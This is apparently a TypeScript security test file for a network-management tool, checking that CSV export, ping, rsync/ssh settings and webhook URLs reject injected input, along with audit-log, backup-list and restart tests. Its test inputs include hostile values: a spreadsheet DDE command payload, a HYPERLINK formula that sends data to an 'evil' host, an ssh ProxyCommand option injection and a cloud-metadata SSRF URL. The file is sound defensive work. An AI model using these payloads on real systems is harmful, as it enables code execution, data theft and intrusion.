import assert from "node:assert/strict";
import { mkdtemp } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import test from "node:test";

// Audit chunk 7: small checks that keep outside text from becoming commands, formulas or requests.
process.chdir(await mkdtemp(path.join(tmpdir(), "hardening-")));
process.env.GATE_SECRET = "test-secret-test-secret";

test("audit log export: text from outside can't become a spreadsheet formula (S-27)", async () => {
  const { auditCsv } = await import("./audit/log.server.ts");
  // A failed sign-in logs the username as typed, without signing in.
  const { mkdir, writeFile } = await import("node:fs/promises");
  await mkdir("data", { recursive: true });
  const entry = {
    at: "2026-12-04T10:00:00.000Z",
    user: "=cmd|' /C calc'!A0",
    address: "10.0.0.9",
    action: "signin.fail",
    detail: '+HYPERLINK("http://evil/?"&A1,"x")',
  };
  await writeFile(path.join("data", "audit.log"), `${JSON.stringify(entry)}\n`);
  const csv = await auditCsv();
  assert.doesNotMatch(csv, /(^|,)"?[=+\-@]/m, "no cell starts with a formula character");
  assert.match(csv, /'=cmd/, "the value is kept, with a ' in front");
  const { csvCell } = await import("./renewals/logic.ts");
  assert.equal(csvCell("=1+1"), "'=1+1");
  assert.equal(csvCell("@SUM(A1)"), "'@SUM(A1)");
  assert.equal(csvCell("plain, text"), '"plain, text"');
});

test("ping never takes a 'host' that is an option (S-28)", async () => {
  const { pingHost } = await import("./probe/ping.server.ts");
  assert.deepEqual(await pingHost("-f"), { ok: false, ms: null, ttl: null });
  assert.deepEqual(await pingHost("10.0.0.1 -c 1000"), { ok: false, ms: null, ttl: null });
});

test("webhooks: HTTPS only, never this server or a link-local address (S-30)", async () => {
  const { checkWebhookUrl } = await import("./renewals/alerts.server.ts");
  assert.match(checkWebhookUrl("https://example.webhook.office.com/webhookb2/abc"), /^https:/);
  assert.match(
    checkWebhookUrl("https://10.20.0.5/relay"),
    /^https:/,
    "a company relay on the internal network is fine",
  );
  assert.throws(() => checkWebhookUrl("http://hooks.slack.com/x"), /must start with https/);
  for (const bad of [
    "https://127.0.0.1:8443/api",
    "https://localhost/x",
    "https://169.254.169.254/latest/meta-data",
    "https://[::1]/x",
  ]) {
    assert.throws(() => checkWebhookUrl(bad), /can't be this server or a link-local address/, bad);
  }
});

test("storage: a username or server name can't be an rsync or ssh option (S-29)", async () => {
  const { cleanTarget } = await import("./storage/settings.server.ts");
  const { DEFAULT_TARGET } = await import("./storage/types.ts");
  const base = {
    ...DEFAULT_TARGET,
    kind: "rsync" as const,
    host: "backup.corp.local",
    username: "portbee",
    folder: "/srv/portbee",
  };
  assert.doesNotThrow(() => cleanTarget(base));
  assert.throws(
    () => cleanTarget({ ...base, username: "--log-file=/tmp/x" }),
    /username can't start with -/,
  );
  assert.throws(() => cleanTarget({ ...base, host: "-oProxyCommand=sh" }), /can't start with -/);
  assert.throws(
    () => cleanTarget({ ...base, kind: "rsyncd", rsyncModule: "backups", username: "-x" }),
    /username can't start with -/,
  );
});

test("long command output keeps its start and end, within the limit", async () => {
  const { appendCapped } = await import("./files/capped.ts");
  let text = "";
  for (let i = 0; i < 50; i++) text = appendCapped(text, `line ${i}\n`.padEnd(100, "x"), 1000);
  assert.ok(text.length <= 1100);
  assert.match(text, /^line 0/);
  assert.match(text, /line 49/);
  assert.match(text, /output cut/);
});

test("audit search reads files backwards and stops early; export streams oldest first (E-8)", async () => {
  const { readAudit, auditCsvRows } = await import("./audit/log.server.ts");
  const { mkdir, writeFile } = await import("node:fs/promises");
  await mkdir("data", { recursive: true });
  // Long multi-byte lines across many 64 KB blocks, in a rotated file and the current one.
  const line = (n: number) =>
    JSON.stringify({
      at: new Date(Date.UTC(2026, 0, 1, 0, 0, n)).toISOString(),
      user: "ünïcødé",
      address: null,
      action: `act.${n}`,
      detail: "é".repeat(500),
    });
  await writeFile(
    path.join("data", "audit-2026-01-01T00-00-00-000Z.log"),
    Array.from({ length: 1500 }, (_, n) => line(n)).join("\n") + "\n",
  );
  await writeFile(
    path.join("data", "audit.log"),
    Array.from({ length: 1500 }, (_, n) => line(1500 + n)).join("\n") + "\n",
  );
  const all = await readAudit("", 5000);
  assert.equal(all.entries.length, 3000);
  assert.deepEqual(
    all.entries.slice(0, 2).map((e) => e.action),
    ["act.2999", "act.2998"],
    "newest first",
  );
  assert.equal(all.entries.at(-1)!.action, "act.0");
  assert.ok(
    all.entries.every((e) => e.user === "ünïcødé" && e.detail === "é".repeat(500)),
    "no character split across blocks",
  );
  const some = await readAudit("act.12", 3);
  assert.deepEqual(
    some.entries.map((e) => e.action),
    ["act.1299", "act.1298", "act.1297"],
  );
  assert.equal(some.more, true);
  const rows: string[] = [];
  for await (const row of auditCsvRows()) rows.push(row);
  assert.equal(rows.length, 3001);
  assert.match(rows[1], /act\.0,/);
  assert.match(rows.at(-1)!, /act\.2999,/);
});

test("audit log on Community: written without a license, only the last 30 days shown", async () => {
  const { audit, auditCutoff, auditCsvRows, readAudit } = await import("./audit/log.server.ts");
  const { COMMUNITY_AUDIT_DAYS } = await import("./edition.ts");
  const { mkdir, rm, writeFile } = await import("node:fs/promises");
  await mkdir("data", { recursive: true });
  await rm(path.join("data", "license.key"), { force: true });
  for (const name of ["audit.log", "audit-2026-01-01T00-00-00-000Z.log"])
    await rm(path.join("data", name), { force: true });
  const now = new Date();
  const daysAgo = (days: number) => new Date(now.getTime() - days * 86_400_000).toISOString();
  const entry = (action: string, at: string) =>
    JSON.stringify({ at, user: "owner", address: null, action, detail: "" });
  await writeFile(
    path.join("data", "audit.log"),
    [entry("old", daysAgo(COMMUNITY_AUDIT_DAYS + 5)), entry("recent", daysAgo(2))].join("\n") +
      "\n",
  );
  await audit("test.now", "", { user: "owner", address: null });
  const since = await auditCutoff(now);
  assert.ok(since, "no license: a cutoff applies");
  assert.equal(now.getTime() - since.getTime(), COMMUNITY_AUDIT_DAYS * 86_400_000);
  const shown = await readAudit("", 500, since);
  assert.deepEqual(
    shown.entries.map((e) => e.action),
    ["test.now", "recent"],
    "written without a license; the old entry is hidden",
  );
  assert.equal((await readAudit("", 500)).entries.length, 3, "the old entry is kept on disk");
  const rows: string[] = [];
  for await (const row of auditCsvRows(since)) rows.push(row);
  assert.equal(rows.length, 3, "export: header and the two recent entries");
});

test("ping processes stay within one server-wide limit", async () => {
  const { withPingSlot, pingSlots, MAX_PING_PROCESSES } = await import("./scan/limit.server.ts");
  let now = 0;
  let most = 0;
  const done = await Promise.all(
    Array.from({ length: MAX_PING_PROCESSES * 3 }, (_, n) =>
      withPingSlot(async () => {
        now++;
        most = Math.max(most, now);
        await new Promise((resolve) => setTimeout(resolve, 5));
        now--;
        if (n % 7 === 0) throw new Error("a failed check frees its slot too");
        return n;
      }).catch(() => -1),
    ),
  );
  assert.equal(most, MAX_PING_PROCESSES);
  assert.equal(
    done.filter((n) => n >= 0).length,
    done.length - Math.ceil((MAX_PING_PROCESSES * 3) / 7),
  );
  assert.deepEqual(pingSlots(), { running: 0, waiting: 0 });
});

test("the backup list is kept between page loads, and still sees every change (E-4)", async () => {
  const copies = await import("./backups/copies.server.ts");
  const { mkdir, writeFile } = await import("node:fs/promises");
  const meta = (ip: string) => ({
    at: new Date().toISOString(),
    refreshedAt: null,
    changed: null,
    by: null,
    how: "manual" as const,
    commands: [],
    bytes: 1,
    vendor: "cisco" as const,
    hash: "x",
    name: "core",
    ip,
  });
  const first = await copies.newRunFolder(new Date(2026, 0, 1, 1, 0, 0));
  await copies.writeCopy(first, meta("10.9.0.1"), "hostname a");
  assert.deepEqual((await copies.allCopies(true)).get("10.9.0.1"), [first]);
  const listed = await copies.allCopies(true);
  listed.get("10.9.0.1")!.push("changed by a caller");
  assert.deepEqual(
    (await copies.allCopies(true)).get("10.9.0.1"),
    [first],
    "callers get their own copy of the list",
  );
  // A run folder added some other way (copied in by hand) is seen too.
  const other = "2026-01-02_01-00-00";
  await mkdir(path.join(copies.configDir(), other), { recursive: true });
  await writeFile(path.join(copies.configDir(), other, "core_10.9.0.1.txt"), "hostname b");
  assert.deepEqual((await copies.allCopies(true)).get("10.9.0.1"), [first, other]);
  await copies.deleteCopy("10.9.0.1", first, "here");
  assert.deepEqual((await copies.allCopies(true)).get("10.9.0.1"), [other]);
});

test("Restart and Stop: offered only where PortBee comes back, or stays stopped", async () => {
  const { power } = await import("./system/power.server.ts");
  const { writeFile } = await import("node:fs/promises");
  const saved = { ...process.env };
  const set = (env: Record<string, string | undefined>) => {
    for (const name of ["INVOCATION_ID", "PORTBEE_LAUNCHER", "PORTBEE_UNIT_FILE"])
      delete process.env[name];
    process.env.PORTBEE_NOT_DOCKER = "1";
    Object.assign(process.env, env);
  };
  try {
    set({});
    let now = power();
    assert.equal(now.restart.ok, false, "started directly: nothing would start it again");
    assert.equal(now.stop.ok, true);
    assert.match(now.startAgain, /npm start/);

    set({ PORTBEE_LAUNCHER: "1" });
    assert.equal(power().restart.ok, true);

    const unit = path.resolve("portbee.service");
    await writeFile(unit, "[Service]\nRestart=always\n");
    set({ INVOCATION_ID: "x", PORTBEE_UNIT_FILE: unit });
    now = power();
    assert.equal(now.restart.ok, true);
    assert.equal(now.stop.ok, false, "an older service would start it again");
    assert.match(now.stop.reason!, /installer again/);
    assert.equal(now.startAgain, "sudo systemctl start portbee");

    await writeFile(unit, "[Service]\nRestart=always\nRestartPreventExitStatus=76\n");
    assert.equal(power().stop.ok, true);
  } finally {
    for (const name of Object.keys(process.env)) if (!(name in saved)) delete process.env[name];
    Object.assign(process.env, saved);
  }
});
